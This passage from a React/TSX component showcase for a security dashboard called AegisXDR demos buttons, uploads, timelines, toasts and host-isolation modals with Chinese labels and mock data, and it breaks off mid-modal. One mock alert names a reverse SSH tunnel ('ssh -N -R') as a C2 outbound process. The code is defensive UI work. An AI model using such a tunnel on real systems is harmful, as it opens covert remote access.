                      checkGroupList.length === 0
                        ? '校验失败：请至少勾选一项审计协议端口'
                        : `校验通过：已选 ${checkGroupList.length} 项审计端口`
                    }
                    options={[
                      { value: 'ssh', label: '22 / SSH' },
                      { value: 'rdp', label: '3389 / RDP' },
                      { value: 'redis', label: '6379 / Redis' },
                      { value: 'docker', label: '2375 / Docker' },
                    ]}
                  />
                  <AegisCheckboxGroup
                    label="启用探针采集能力（卡片多选）"
                    layout="card"
                    values={cardMultiValues}
                    onChange={setCardMultiValues}
                    options={[
                      { value: 'ebpf', label: 'eBPF 内核采集', description: '低开销追踪系统调用' },
                      { value: 'tls', label: 'TLS 加密解析', description: '识别异常 JA4 指纹' },
                      { value: 'decoy', label: '勒索诱饵防护', description: '自动诱捕加密勒索进程' },
                    ]}
                  />
                </div>
              </div>
            </div>
          </div>

          {/* 表单设计规范汇总条 */}
          <div className="rounded-xl border border-slate-200/80 dark:border-white/[0.07] bg-white/60 dark:bg-white/[0.025] px-4 py-3 grid grid-cols-1 sm:grid-cols-2 lg:grid-cols-4 gap-3 text-xs">
            <div>
              <p className="text-[11px] text-slate-400 dark:text-slate-500">高度与圆角规范</p>
              <p className="mt-0.5 font-mono tabular-nums font-semibold text-slate-900 dark:text-slate-100">
                单行 {AEGIS_FORM_SPEC.controlMinHeightPx}px · 控件 12px · 复选 5px
              </p>
            </div>
            <div>
              <p className="text-[11px] text-slate-400 dark:text-slate-500">表单字号与间距</p>
              <p className="mt-0.5 font-mono tabular-nums font-semibold text-slate-900 dark:text-slate-100">
                标签 12px · 值 13px · 提示 11px · 距 6px
              </p>
            </div>
            <div>
              <p className="text-[11px] text-slate-400 dark:text-slate-500">校验失败规范</p>
              <p className="mt-0.5 font-semibold text-rose-600 dark:text-rose-400">
                Rose-400 描边 + 浅红底色 + 告警图标
              </p>
            </div>
            <div>
              <p className="text-[11px] text-slate-400 dark:text-slate-500">状态与必填约束</p>
              <p className="mt-0.5 font-mono font-medium text-slate-800 dark:text-slate-200">
                default / error / success / disabled · *
              </p>
            </div>
          </div>
        </section>
      )}

      {/* 07. BUTTONS (2 sizes × 8 types) */}
      {showSection('button') && (
        <section className="space-y-5">
          <SectionHeading
            index="07"
            title="按钮组件（Button · 2 档尺寸 × 8 类形态）"
            description="严格双档尺寸规范：表格操作列统一 26px 高度（rounded-lg），其余全局场景统一 32px 高度（rounded-xl）；涵盖主、默认、禁用、危险、加载、文字、带图标、下拉拆分 8 类按钮"
            pickedLabel={picks.button}
          />
          <div className="space-y-5">
            {/* 样式 A：32px 标准按钮全家族 */}
            <div className="p-5 rounded-2xl bg-white/75 dark:bg-slate-900/65 border border-slate-200/80 dark:border-white/10 space-y-4">
              <VariantHeader
                name="样式 A：全局标准按钮（32px · 表单 / 工具栏 / 弹框抽屉通用）"
                subtitle="统一 h-8 (32px) 高度 · 包含主按钮、默认按钮、禁用按钮、危险按钮、加载按钮、文字按钮与带图标按钮"
                selected={picks.button === 'aurora + glass（流光主次组合）'}
                onPick={() =>
                  setPicks((p) => ({ ...p, button: 'aurora + glass（流光主次组合）' }))
                }
              />
              <div className="flex flex-wrap items-center gap-2.5">
                <AegisButton
                  variant="primary"
                  onClick={() => pushToast('capsule', 'success', '已触发主按钮动作')}
                >
                  主按钮
                </AegisButton>
                <AegisButton
                  variant="default"
                  onClick={() => pushToast('capsule', 'info', '已触发默认按钮动作')}
                >
                  默认按钮
                </AegisButton>
                <AegisButton variant="primary" disabled>
                  禁用主按钮
                </AegisButton>
                <AegisButton variant="default" disabled>
                  禁用默认按钮
                </AegisButton>
                <AegisButton
                  variant="danger"
                  onClick={() => openModal('danger')}
                >
                  危险按钮
                </AegisButton>
                <AegisButton
                  variant="primary"
                  loading={btnLoading}
                  onClick={() => {
                    setBtnLoading(true);
                    setTimeout(() => {
                      setBtnLoading(false);
                      pushToast('capsule', 'success', '探针配置同步完成');
                    }, 1200);
                  }}
                >
                  {btnLoading ? '加载中...' : '加载按钮'}
                </AegisButton>
                <AegisButton
                  variant="text"
                  onClick={() => pushToast('capsule', 'info', '已触发文字按钮动作')}
                >
                  文字按钮
                </AegisButton>
                <AegisButton
                  variant="primary"
                  leftIcon={<Plus className="w-3.5 h-3.5" />}
                  onClick={() => pushToast('capsule', 'success', '已新建防护策略')}
                >
                  带图标主按钮
                </AegisButton>
                <AegisButton
                  variant="default"
                  rightIcon={<ArrowRight className="w-3.5 h-3.5" />}
                  onClick={() => pushToast('capsule', 'info', '进入下一步核验')}
                >
                  带尾标图标
                </AegisButton>
                <AegisIconButton
                  variant="default"
                  label="刷新传感器状态"
                  onClick={() => pushToast('capsule', 'info', '已刷新最新传感器状态')}
                >
                  <RefreshCw className="w-3.5 h-3.5" />
                </AegisIconButton>
              </div>
            </div>

            {/* 样式 B & C：下拉拆分按钮 (32px) + 表格操作列按钮 (26px) */}
            <div className="grid grid-cols-1 lg:grid-cols-2 gap-5">
              <div className="p-5 rounded-2xl bg-white/75 dark:bg-slate-900/65 border border-slate-200/80 dark:border-white/10 space-y-4">
                <VariantHeader
                  name="样式 B：下拉拆分按钮与按钮组（32px）"
                  subtitle="主色填充拆分 & 默认描边拆分，菜单支持标题、描述副文与危险分割区"
                  selected={picks.button === 'split + group（复合操作组合）'}
                  onPick={() =>
                    setPicks((p) => ({ ...p, button: 'split + group（复合操作组合）' }))
                  }
                />
                <div className="flex flex-wrap items-center gap-3">
                  <AegisButtonGroup
                    value={btnRange}
                    onChange={setBtnRange}
                    items={[
                      { id: 'list', label: '列表', icon: <LayoutList className="w-3.5 h-3.5" /> },
                      { id: 'card', label: '卡片', icon: <LayoutGrid className="w-3.5 h-3.5" /> },
                    ]}
                  />

                  <AegisSplitButton
                    variant="primary"
                    primaryLabel="立即扫描"
                    primaryIcon={<Play className="w-3.5 h-3.5" />}
                    onPrimaryClick={() => pushToast('capsule', 'success', '已启动全量端口安全扫描')}
                    menuHeader="选择扫描执行模式"
                    menuItems={[
                      {
                        id: 'full',
                        label: '立即全量扫描',
                        description: '覆盖全端口与最新 PoC 规则库',
                        icon: <Play className="w-3.5 h-3.5" />,
                        onClick: () => pushToast('capsule', 'success', '已开始立即全量扫描'),
                      },
                      {
                        id: 'incremental',
                        label: '增量快速扫描',
                        description: '仅针对近 24h 新增开放端口检测',
                        icon: <Zap className="w-3.5 h-3.5" />,
                        onClick: () => pushToast('capsule', 'info', '已启动增量快速扫描'),
                      },
                      {
                        id: 'scheduled',
                        label: '定时周期巡检',
                        description: '按每周维护窗口自动调度执行',
                        icon: <Clock className="w-3.5 h-3.5" />,
                        onClick: () => pushToast('capsule', 'info', '已切换至定时周期巡检'),
                      },
                      {
                        id: 'stop',
                        label: '终止全部运行中任务',
                        icon: <StopCircle className="w-3.5 h-3.5" />,
                        danger: true,
                        onClick: () => pushToast('aurora-pill', 'warning', '已终止全部运行中扫描任务'),
                      },
                    ]}
                  />

                  <AegisSplitButton
                    variant="default"
                    primaryLabel="导出清单"
                    primaryIcon={<Download className="w-3.5 h-3.5" />}
                    onPrimaryClick={() => pushToast('capsule', 'info', '正在导出 CSV 资产清单...')}
                    menuItems={[
                      {
                        id: 'csv',
                        label: '导出为 CSV 表格',
                        onClick: () => pushToast('capsule', 'success', 'CSV 文件导出成功'),
                      },
                      {
                        id: 'json',
                        label: '导出为 JSON 指纹',
                        onClick: () => pushToast('capsule', 'success', 'JSON 指纹导出成功'),
                      },
                    ]}
                  />
                </div>
              </div>

              <div className="p-5 rounded-2xl bg-white/75 dark:bg-slate-900/65 border border-slate-200/80 dark:border-white/10 space-y-4">
                <VariantHeader
                  name="样式 C：表格操作列专属按钮（26px）"
                  subtitle="仅用于表格行内操作列，固定 h-[26px] 高度与 8px (rounded-lg) 圆角"
                  selected={picks.button === 'table-26px（表格操作列专属）'}
                  onPick={() =>
                    setPicks((p) => ({ ...p, button: 'table-26px（表格操作列专属）' }))
                  }
                />
                <div className="rounded-xl border border-slate-200/80 dark:border-white/[0.08] bg-slate-50/70 dark:bg-white/[0.025] px-4 py-2.5 flex flex-wrap items-center justify-between gap-3">
                  <span className="font-mono text-xs text-slate-600 dark:text-slate-300">
                    prod-api-gw-02 · 10.24.18.14
                  </span>
                  <div className="flex flex-wrap items-center gap-1.5">
                    <AegisButton
                      size="table"
                      variant="primary"
                      onClick={() => openDrawer('md')}
                    >
                      研判
                    </AegisButton>
                    <AegisButton
                      size="table"
                      variant="default"
                      leftIcon={<Download className="w-3 h-3" />}
                      onClick={() => pushToast('capsule', 'info', '已导出节点日志')}
                    >
                      日志
                    </AegisButton>
                    <AegisButton
                      size="table"
                      variant="danger"
                      onClick={() => openModal('danger')}
                    >
                      隔离
                    </AegisButton>
                    <AegisButton
                      size="table"
                      variant="text"
                      onClick={() => pushToast('capsule', 'info', '已查看详情')}
                    >
                      详情
                    </AegisButton>
                    <AegisButton size="table" variant="default" disabled>
                      禁用
                    </AegisButton>
                    <AegisIconButton
                      size="table"
                      variant="danger"
                      label="删除条目"
                      onClick={() => pushToast('aurora-pill', 'warning', '已忽略选中条目')}
                    >
                      <Trash2 className="w-3.5 h-3.5" />
                    </AegisIconButton>
                  </div>
                </div>
              </div>
            </div>
          </div>

          {/* 按钮设计规范汇总条 */}
          <div className="rounded-xl border border-slate-200/80 dark:border-white/[0.07] bg-white/60 dark:bg-white/[0.025] px-4 py-3 grid grid-cols-1 sm:grid-cols-2 lg:grid-cols-4 gap-3 text-xs">
            <div>
              <p className="text-[11px] text-slate-400 dark:text-slate-500">双档高度规范</p>
              <p className="mt-0.5 font-mono tabular-nums font-semibold text-slate-900 dark:text-slate-100">
                表格操作列 {AEGIS_BUTTON_SPEC.tableHeightPx}px · 其余全部 {AEGIS_BUTTON_SPEC.defaultHeightPx}px
              </p>
            </div>
            <div>
              <p className="text-[11px] text-slate-400 dark:text-slate-500">圆角与内边距</p>
              <p className="mt-0.5 font-mono tabular-nums font-semibold text-slate-900 dark:text-slate-100">
                26px → 8px (px-2.5) · 32px → 12px (px-3.5)
              </p>
            </div>
            <div>
              <p className="text-[11px] text-slate-400 dark:text-slate-500">覆盖按钮类型（8 类）</p>
              <p className="mt-0.5 font-medium text-slate-800 dark:text-slate-200">
                主/默认/禁用/危险/加载/文字/带图标/下拉拆分
              </p>
            </div>
            <div>
              <p className="text-[11px] text-slate-400 dark:text-slate-500">交互与对齐约束</p>
              <p className="mt-0.5 font-mono font-medium text-slate-800 dark:text-slate-200">
                whitespace-nowrap · active:scale-[0.98]
              </p>
            </div>
          </div>
        </section>
      )}

      {/* 08. UPLOAD (5 styles) */}
      {showSection('upload') && (
        <section className="space-y-5">
          <SectionHeading
            index="08"
            title="上传组件（Upload · 5 种形态）"
            description="磨砂拖拽区、表单紧凑单行、多文件进度队列、附件缩略网格及头像徽标上传"
            pickedLabel={picks.upload}
          />
          <div className="grid grid-cols-1 lg:grid-cols-2 gap-5">
            <div className="p-5 rounded-2xl bg-white/75 dark:bg-slate-900/65 border border-slate-200/80 dark:border-white/10 space-y-5">
              <div>
                <VariantHeader
                  name="样式 A：磨砂拖拽上传区（Dropzone）"
                  subtitle="支持拖拽悬停高光与文件列表管理"
                  selected={picks.upload === 'dropzone（磨砂拖拽区）'}
                  onPick={() => setPicks((p) => ({ ...p, upload: 'dropzone（磨砂拖拽区）' }))}
                />
                <AegisUpload
                  variant="dropzone"
                  files={uploadFiles.slice(0, 1)}
                  onAddFiles={handleAddFiles}
                  onRemoveFile={(id) =>
                    setUploadFiles((prev) => prev.filter((item) => item.id !== id))
                  }
                />
              </div>

              <div className="pt-4 border-t border-slate-200/70 dark:border-white/[0.07]">
                <VariantHeader
                  name="样式 B：紧凑单行上传（Compact）"
                  subtitle="适合表单内部单文件证书导入"
                  selected={picks.upload === 'compact（紧凑单行）'}
                  onPick={() => setPicks((p) => ({ ...p, upload: 'compact（紧凑单行）' }))}
                />
                <AegisUpload
                  variant="compact"
                  files={uploadFiles}
                  onAddFiles={handleAddFiles}
                  onRemoveFile={(id) =>
                    setUploadFiles((prev) => prev.filter((item) => item.id !== id))
                  }
                />
              </div>

              <div className="pt-4 border-t border-slate-200/70 dark:border-white/[0.07]">
                <VariantHeader
                  name="样式 C：头像 / 租户徽标上传（Avatar）"
                  subtitle="悬停显示相机遮罩，适合个人与团队配置页"
                  selected={picks.upload === 'avatar（头像徽标）'}
                  onPick={() => setPicks((p) => ({ ...p, upload: 'avatar（头像徽标）' }))}
                />
                <AegisUpload
                  variant="avatar"
                  files={uploadFiles}
                  onAddFiles={handleAddFiles}
                  onRemoveFile={() => {}}
                />
              </div>
            </div>

            <div className="space-y-5">
              <div className="p-5 rounded-2xl bg-white/75 dark:bg-slate-900/65 border border-slate-200/80 dark:border-white/10 space-y-3">
                <VariantHeader
                  name="样式 D：多文件校验队列（Queue）"
                  subtitle="含进度条、校验失败提示与一键重试操作"
                  selected={picks.upload === 'queue（多文件队列）'}
                  onPick={() => setPicks((p) => ({ ...p, upload: 'queue（多文件队列）' }))}
                />
                <AegisUpload
                  variant="queue"
                  files={uploadFiles}
                  onAddFiles={handleAddFiles}
                  onRemoveFile={(id) =>
                    setUploadFiles((prev) => prev.filter((item) => item.id !== id))
                  }
                  onRetryFile={(id) => {
                    setUploadFiles((prev) =>
                      prev.map((item) =>
                        item.id === id
                          ? { ...item, status: 'done', progress: 100, errorText: undefined }
                          : item
                      )
                    );
                    pushToast('capsule', 'success', '文件重新校验通过');
                  }}
                />
              </div>

              <div className="p-5 rounded-2xl bg-white/75 dark:bg-slate-900/65 border border-slate-200/80 dark:border-white/10 space-y-3">
                <VariantHeader
                  name="样式 E：可视化附件网格（Thumbnail Grid）"
                  subtitle="卡片式多附件预览，悬停快速移除"
                  selected={picks.upload === 'thumbnail-grid（附件网格）'}
                  onPick={() => setPicks((p) => ({ ...p, upload: 'thumbnail-grid（附件网格）' }))}
                />
                <AegisUpload
                  variant="thumbnail-grid"
                  files={uploadFiles}
                  onAddFiles={handleAddFiles}
                  onRemoveFile={(id) =>
                    setUploadFiles((prev) => prev.filter((item) => item.id !== id))
                  }
                />
              </div>
            </div>
          </div>
        </section>
      )}

      {/* 09. TABLE ROW ACTIONS (5 styles) */}
      {showSection('row-actions') && (
        <section className="space-y-5">
          <SectionHeading
            index="09"
            title="表格行操作（Row Actions · 5 种形态）"
            description="内联文字链、图标微操作组、主操作+收纳菜单、胶囊显隐操作条及行内二次防误触确认"
            pickedLabel={picks.rowActions}
          />
          <div className="flex flex-wrap items-center justify-between gap-3">
            <AegisTabs
              variant="segmented"
              value={rowActionStyle}
              onChange={(v) => setRowActionStyle(v)}
              items={[
                { id: 'inline-text', label: '内联文字链' },
                { id: 'icon-toolbar', label: '图标操作组' },
                { id: 'dropdown', label: '主操作+收纳菜单' },
                { id: 'hover-reveal', label: '胶囊显隐条' },
                { id: 'confirm-inline', label: '行内二次确认' },
              ]}
            />
            <AegisButton
              variant="subtle"
              leftIcon={<Check className="w-3.5 h-3.5" />}
              onClick={() =>
                setPicks((p) => ({
                  ...p,
                  rowActions: rowActionStyle,
                }))
              }
            >
              设为行操作首选
            </AegisButton>
          </div>
          <AegisTable
            variant="glass"
            columns={rowActionColumns}
            data={SAMPLE_ROWS.slice(0, 3)}
            rowKey={(r) => r.id}
          />
        </section>
      )}

      {/* 10. TIMELINE (5 styles) */}
      {showSection('timeline') && (
        <section className="space-y-5">
          <SectionHeading
            index="10"
            title="时间线组件（Timeline · 5 种形态）"
            description="横向处置步骤条、纵轴溯源线、高密流水线、双侧交错里程碑及可折叠分组日志线"
            pickedLabel={picks.timeline}
          />
          <div className="space-y-5">
            <div className="p-5 rounded-2xl bg-white/75 dark:bg-slate-900/65 border border-slate-200/80 dark:border-white/10 space-y-3">
              <VariantHeader
                name="样式 A：横向事件处置步骤条（Stepper）"
                subtitle="点击节点可切换当前所处阶段，适配事件生命周期编排"
                selected={picks.timeline === 'stepper（横向阶段条）'}
                onPick={() => setPicks((p) => ({ ...p, timeline: 'stepper（横向阶段条）' }))}
              />
              <AegisTimeline
                variant="stepper"
                items={STEPPER_NODES}
                activeStepIndex={stepperIdx}
                onSelectStep={setStepperIdx}
              />
            </div>

            <div className="grid grid-cols-1 lg:grid-cols-12 gap-5">
              <div className="lg:col-span-7 p-5 rounded-2xl bg-white/75 dark:bg-slate-900/65 border border-slate-200/80 dark:border-white/10 space-y-4">
                <VariantHeader
                  name="样式 B：纵轴溯源时间线（Audit）"
                  subtitle="带语义节点图标、操作人与终端载荷视图"
                  selected={picks.timeline === 'audit（纵轴溯源线）'}
                  onPick={() => setPicks((p) => ({ ...p, timeline: 'audit（纵轴溯源线）' }))}
                />
                <AegisTimeline variant="audit" items={TIMELINE_EVENTS} />
              </div>

              <div className="lg:col-span-5 space-y-5">
                <div className="p-5 rounded-2xl bg-white/75 dark:bg-slate-900/65 border border-slate-200/80 dark:border-white/10 space-y-4">
                  <VariantHeader
                    name="样式 C：高密流水时间线（Compact）"
                    subtitle="适合窄幅侧边栏或详情卡内的审计摘要"
                    selected={picks.timeline === 'compact（高密流水线）'}
                    onPick={() => setPicks((p) => ({ ...p, timeline: 'compact（高密流水线）' }))}
                  />
                  <AegisTimeline variant="compact" items={TIMELINE_EVENTS} />
                </div>

                <div className="p-5 rounded-2xl bg-white/75 dark:bg-slate-900/65 border border-slate-200/80 dark:border-white/10 space-y-4">
                  <VariantHeader
                    name="样式 D：可折叠分组时间线（Collapsible）"
                    subtitle="按日期聚合事件，点击标题栏即可展开收起"
                    selected={picks.timeline === 'collapsible（可折叠日志线）'}
                    onPick={() =>
                      setPicks((p) => ({ ...p, timeline: 'collapsible（可折叠日志线）' }))
                    }
                  />
                  <AegisTimeline variant="collapsible" items={TIMELINE_EVENTS} />
                </div>
              </div>
            </div>

            <div className="p-5 rounded-2xl bg-white/75 dark:bg-slate-900/65 border border-slate-200/80 dark:border-white/10 space-y-4">
              <VariantHeader
                name="样式 E：双侧交错里程碑（Alternating）"
                subtitle="中轴对称交错排布，适合安全复盘报告或攻击杀伤链总览"
                selected={picks.timeline === 'alternating（双侧交错线）'}
                onPick={() => setPicks((p) => ({ ...p, timeline: 'alternating（双侧交错线）' }))}
              />
              <AegisTimeline variant="alternating" items={TIMELINE_EVENTS} />
            </div>
          </div>
        </section>
      )}

      {/* 11. EMPTY & STATE CONTROLS */}
      {showSection('state') && (
        <section className="space-y-5">
          <SectionHeading
            index="11"
            title="空状态与控状态（State Views · 6+ 种形态）"
            description="磨砂空态、内嵌空态、异常重试态、权限锁定态、引导清单态、多规格骨架屏与语义控状态标签"
            pickedLabel={picks.state}
          />

          <div className="p-5 rounded-2xl bg-white/75 dark:bg-slate-900/65 border border-slate-200/80 dark:border-white/10 space-y-4">
            <VariantHeader
              name="语义控状态标识（纯文本图标 vs 微边框胶囊）"
              subtitle="含运行正常、存在告警、高危阻断、微隔离、探针离线与实时遥测 6 种语义"
              selected={picks.state === 'glass-empty + semantic（磨砂空态与控状态）'}
              onPick={() =>
                setPicks((p) => ({
                  ...p,
                  state: 'glass-empty + semantic（磨砂空态与控状态）',
                }))
              }
            />
            <div className="flex flex-wrap items-center gap-6">
              {(
                ['healthy', 'warning', 'critical', 'isolated', 'offline', 'streaming'] as AegisSemanticState[]
              ).map((st) => (
                <AegisStatusControl key={`in-${st}`} state={st} styleType="inline" />
              ))}
            </div>
            <div className="flex flex-wrap items-center gap-2.5 pt-2 border-t border-slate-200/70 dark:border-white/[0.07]">
              {(
                ['healthy', 'warning', 'critical', 'isolated', 'offline', 'streaming'] as AegisSemanticState[]
              ).map((st) => (
                <AegisStatusControl key={`sf-${st}`} state={st} styleType="surface" />
              ))}
            </div>
          </div>

          <div className="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-3 gap-4">
            <AegisEmptyState
              variant="glass"
              title="暂无匹配的威胁告警"
              description="当前筛选条件或时间范围内未捕获任何告警记录，可尝试清空过滤条件。"
              actionLabel="重置筛选条件"
              onAction={() => pushToast('capsule', 'info', '已重置筛选条件')}
            />
            <AegisEmptyState
              variant="inline"
              title="该主机尚未绑定策略"
              description="绑定微隔离策略后将在此展示命中规则明细。"
              actionLabel="立即绑定"
              onAction={() => openModal('glass')}
            />
            <AegisEmptyState
              variant="error"
              title="传感器遥测流连接中断"
              description="与核心采集网关通信超时（ERR_TIMEOUT），请检查探针证书或网络策略。"
              actionLabel="重试连接"
              onAction={() => pushToast('capsule', 'success', '已重新建立传感器心跳')}
              secondaryLabel="查看日志"
              onSecondaryAction={() => openDrawer('md')}
            />
            <AegisEmptyState
              variant="permission"
              title="当前角色无权查看敏感载荷"
              description="需要安全审计员（SecAdmin）及以上权限方可解密原始数据包。"
              actionLabel="发起审批申请"
              onAction={() => pushToast('capsule', 'info', '权限工单已提交至管理员')}
            />
            <div className="md:col-span-2">
              <AegisEmptyState
                variant="onboarding"
                title="首次接入 AegisXDR 安全基线"
                description="完成以下三个基础步骤后即可开启全网威胁关联与自动化响应："
                actionLabel="开始一键接入向导"
                onAction={() => openModal('glass')}
              />
            </div>
          </div>

          <div className="space-y-3">
            <div className="flex flex-wrap items-center justify-between gap-3">
              <span className="text-xs font-medium text-slate-700 dark:text-slate-300">
                骨架屏加载占位切换（Skeleton）
              </span>
              <AegisTabs
                variant="segmented"
                value={skeletonMode}
                onChange={setSkeletonMode}
                items={[
                  { id: 'none', label: '关闭预览' },
                  { id: 'rows', label: '表格行骨架屏' },
                  { id: 'cards', label: '网格卡片骨架屏' },
                ]}
              />
            </div>
            {skeletonMode === 'rows' && <AegisSkeletonRows rows={3} />}
            {skeletonMode === 'cards' && <AegisSkeletonCards count={3} />}
          </div>
        </section>
      )}

      {/* 12. TOAST (3 clean suites × 4 tones, top-right) */}
      {showSection('toast') && (
        <section className="space-y-5">
          <SectionHeading
            index="12"
            title="Toast 消息提示（Toast · 4 套纯净磨砂样式 × 4 类语义 · 右上角弹出）"
            description="固定视口右上角弹出，纯净中性磨砂外壳（无彩色背景）；涵盖单行胶囊与带描述小文字双行样式，全套配备双重脉冲光环、入场扫光与 Spring 弹性堆叠"
            pickedLabel={picks.toast}
          />

          <div className="grid grid-cols-1 xl:grid-cols-2 gap-5">
            {AEGIS_TOAST_SUITES.map((suite) => {
              const hasDesc = suite.id === 'aurora-pill-detail' || suite.id === 'aurora-glass';
              const previewItems: {
                tone: AegisToastTone;
                btnLabel: string;
                title: string;
                description?: string;
                btnVariant: 'primary' | 'danger' | 'default' | 'text';
              }[] = [
                {
                  tone: 'success',
                  btnLabel: '成功',
                  title: '策略规则下发成功',
                  description: hasDesc ? '已同步至 42 台生产集群主机并生效。' : undefined,
                  btnVariant: 'primary',
                },
                {
                  tone: 'error',
                  btnLabel: '失败',
                  title: '传感器心跳同步失败',
                  description: hasDesc ? '节点 ndr-edge-07 超时，请检查网络策略。' : undefined,
                  btnVariant: 'danger',
                },
                {
                  tone: 'warning',
                  btnLabel: '警告',
                  title: '捕获高危端口外连风险',
                  description: hasDesc ? 'prod-api-gw-02 检测到异常 TCP/2244 外连。' : undefined,
                  btnVariant: 'default',
                },
                {
                  tone: 'info',
                  btnLabel: '提示',
                  title: '脆弱性指纹库已更新至 v4.12',
                  description: hasDesc ? '新增 18 条 CVE 检测表达式并同步生效。' : undefined,
                  btnVariant: 'default',
                },
              ];

              const suitePickLabel = `${suite.id}（${suite.name.split('：')[1]?.split('（')[0] ?? suite.id}）`;

              return (
                <div
                  key={suite.id}
                  className="p-5 rounded-2xl bg-white/75 dark:bg-slate-900/65 border border-slate-200/80 dark:border-white/10 space-y-4 flex flex-col justify-between"
                >
                  <div className="space-y-4">
                    <VariantHeader
                      name={suite.name}
                      subtitle={suite.subtitle}
                      selected={picks.toast === suitePickLabel}
                      onPick={() => setPicks((p) => ({ ...p, toast: suitePickLabel }))}
                    />

                    {/* 静态四态视觉预览区（点击卡片即可在右上角实时弹出） */}
                    <div className="p-3.5 rounded-xl border border-dashed border-slate-200/90 dark:border-white/10 bg-slate-50/75 dark:bg-white/[0.025] grid grid-cols-1 sm:grid-cols-2 gap-2.5">
                      {previewItems.map((item) => (
                        <div
                          key={item.tone}
                          onClick={() =>
                            pushToast(suite.id, item.tone, item.title, item.description)
                          }
                          className="cursor-pointer transition-transform duration-150 hover:scale-[1.01]"
                          title="点击在右上角预览弹出效果"
                        >
                          <AegisToastCard
                            preview
                            item={{
                              id: `preview-${suite.id}-${item.tone}`,
                              variant: suite.id,
                              tone: item.tone,
                              title: item.title,
                              description: item.description,
                            }}
                          />
                        </div>
                      ))}
                    </div>
                  </div>

                  {/* 右上角实时触发按钮栏 */}
                  <div className="pt-3 border-t border-slate-200/70 dark:border-white/[0.07] flex flex-wrap items-center justify-between gap-2">
                    <div className="flex flex-wrap items-center gap-1.5">
                      {previewItems.map((item) => (
                        <AegisButton
                          key={item.tone}
                          variant={item.btnVariant}
                          onClick={() =>
                            pushToast(suite.id, item.tone, item.title, item.description)
                          }
                        >
                          {item.btnLabel}
                        </AegisButton>
                      ))}
                    </div>

                    <AegisButton
                      variant="default"
                      leftIcon={<Bell className="w-3.5 h-3.5 text-violet-500" />}
                      onClick={() => triggerToastBurst(suite.id)}
                    >
                      右上角连发演示
                    </AegisButton>
                  </div>
                </div>
              );
            })}
          </div>
        </section>
      )}

      {/* LIVE MODAL PREVIEWS */}
      <AegisModal
        open={activeModal === 'glass'}
        onClose={() => setActiveModal(null)}
        variant="glass"
        size="standard"
        title="新建微隔离防护规则"
        subtitle="策略将实时编译并下发至所属集群的全部在线 Agent 探针"
        footerLeft={
          <span className="font-mono tabular-nums text-[11px] text-slate-400 dark:text-slate-500">
            560px 标准 · z-index: 1000
          </span>
        }
        footer={
          <>
            <AegisButton variant="ghost" onClick={() => setActiveModal(null)}>
              取消
            </AegisButton>
            <AegisButton
              variant="aurora"
              onClick={() => {
                setActiveModal(null);
                pushToast('capsule', 'success', `规则 ${modalRuleName} 已保存并下发`);
              }}
            >
              保存并下发
            </AegisButton>
          </>
        }
      >
        <div className="space-y-4">
          <div className="rounded-xl bg-slate-50/90 dark:bg-white/[0.035] border border-slate-200/80 dark:border-white/[0.08] px-4 py-2.5 flex flex-wrap items-center gap-x-3 gap-y-1 text-xs text-slate-600 dark:text-slate-300">
            <span>
              生效节点{' '}
              <strong className="font-mono tabular-nums font-semibold text-slate-900 dark:text-white">
                42
              </strong>{' '}
              台
            </span>
            <span aria-hidden="true" className="text-slate-300 dark:text-slate-600">
              ·
            </span>
            <span>下发引擎 eBPF L4/L7</span>
            <span aria-hidden="true" className="text-slate-300 dark:text-slate-600">
              ·
            </span>
            <span className="text-violet-700 dark:text-violet-300 font-medium">预计 1.2s 全量同步</span>
          </div>

          <AegisInput
            label="规则标识名称"
            helperText="建议使用小写字母与连字符命名，下发后支持按规则名快速溯源"
            value={modalRuleName}
            onChange={(e) => setModalRuleName(e.target.value)}
            onClear={() => setModalRuleName('')}
          />

          <div className="grid grid-cols-1 sm:grid-cols-2 gap-4">
            <AegisSelect
              variant="searchable"
              label="作用域集群"
              options={SELECT_ASSET_OPTIONS}
              value={selectSearch}
              onChange={setSelectSearch}
            />
            <AegisSelect
              variant="standard"
              label="命中处置动作"
              options={MODAL_ACTION_OPTIONS}
              value={modalActionMode}
              onChange={setModalActionMode}
            />
          </div>

          <div className="rounded-xl border border-slate-200/80 dark:border-white/[0.08] bg-white/60 dark:bg-white/[0.02] px-4 py-3 flex items-center justify-between gap-4">
            <div className="min-w-0">
              <p className="text-[13px] font-medium text-slate-900 dark:text-slate-100">
                下发后立即热生效
              </p>
              <p className="text-[11px] text-slate-500 dark:text-slate-400 mt-0.5">
                跳过灰度观察窗口，直接挂载至节点内核态钩子
              </p>
            </div>
            <AegisSwitch
              checked={modalImmediateEnable}
              onChange={setModalImmediateEnable}
              label="下发后立即热生效"
            />
          </div>
        </div>
      </AegisModal>

      <AegisModal
        open={activeModal === 'danger'}
        onClose={() => setActiveModal(null)}
        variant="danger"
        size="standard"
        title="确认主机网络隔离操作"
        subtitle="隔离后除控制面心跳外，该节点所有入向与出向业务端口将被立即阻断"
        footerLeft={
          <span className="text-[11px] text-slate-400 dark:text-slate-500">
            高危操作将同步写入不可篡改审计日志
          </span>
        }
        footer={
          <>
            <AegisButton variant="ghost" onClick={() => setActiveModal(null)}>
              暂不隔离
            </AegisButton>
            <AegisButton
              variant="danger"
              disabled={dangerConfirmHost.trim() !== 'prod-api-gw-02'}
              onClick={() => {
                setActiveModal(null);
                setDangerConfirmHost('');
                pushToast('capsule', 'warning', '已对 prod-api-gw-02 执行主机网络隔离');
              }}
            >
              确认立即隔离
            </AegisButton>
          </>
        }
      >
        <div className="space-y-4">
          <div className="p-4 rounded-xl bg-rose-500/[0.06] dark:bg-rose-500/[0.11] border border-rose-500/20 space-y-3">
            <div className="flex flex-wrap items-center justify-between gap-2">
              <div className="flex items-center gap-2 min-w-0">
                <span className="font-mono text-[13px] font-semibold text-slate-900 dark:text-white">
                  prod-api-gw-02
                </span>
                <span aria-hidden="true" className="text-slate-300 dark:text-slate-600">
                  ·
                </span>
                <span className="font-mono tabular-nums text-xs text-slate-500 dark:text-slate-400">
                  10.24.18.14
                </span>
              </div>
              <SeverityText severity="critical" />
            </div>

            <div className="grid grid-cols-1 sm:grid-cols-2 gap-x-4 gap-y-2.5 pt-2.5 border-t border-rose-500/15 text-xs">
              <div>
                <p className="text-[11px] text-slate-500 dark:text-slate-400">触发高危告警</p>
                <p className="mt-0.5 font-medium text-slate-800 dark:text-slate-100">
                  2244 非标准端口异常外连 C2
                </p>
              </div>
              <div>
                <p className="text-[11px] text-slate-500 dark:text-slate-400">关联进程与载荷</p>
                <p className="mt-0.5 font-mono tabular-nums text-slate-800 dark:text-slate-100">
                  ssh -N -R · PID 29410
                </p>
              </div>
              <div>
